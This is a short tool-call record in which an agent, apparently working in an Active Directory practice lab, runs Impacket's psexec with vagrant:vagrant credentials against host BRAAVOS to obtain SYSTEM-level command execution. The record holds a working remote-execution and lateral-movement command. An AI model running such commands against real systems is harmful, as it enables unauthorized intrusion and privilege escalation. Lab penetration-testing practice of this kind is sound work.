# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 psexec 在 BRAAVOS 获取 SYSTEM 身份输出","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 echo '=== psexec vagrant@BRAAVOS whoami ==='; timeout 90 python3 ~/.local/bin/psexec.py vagrant:vagrant@192.168.56.23 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -12","timeout":150},"identifier":"braavos_psexec_whoami"}
```

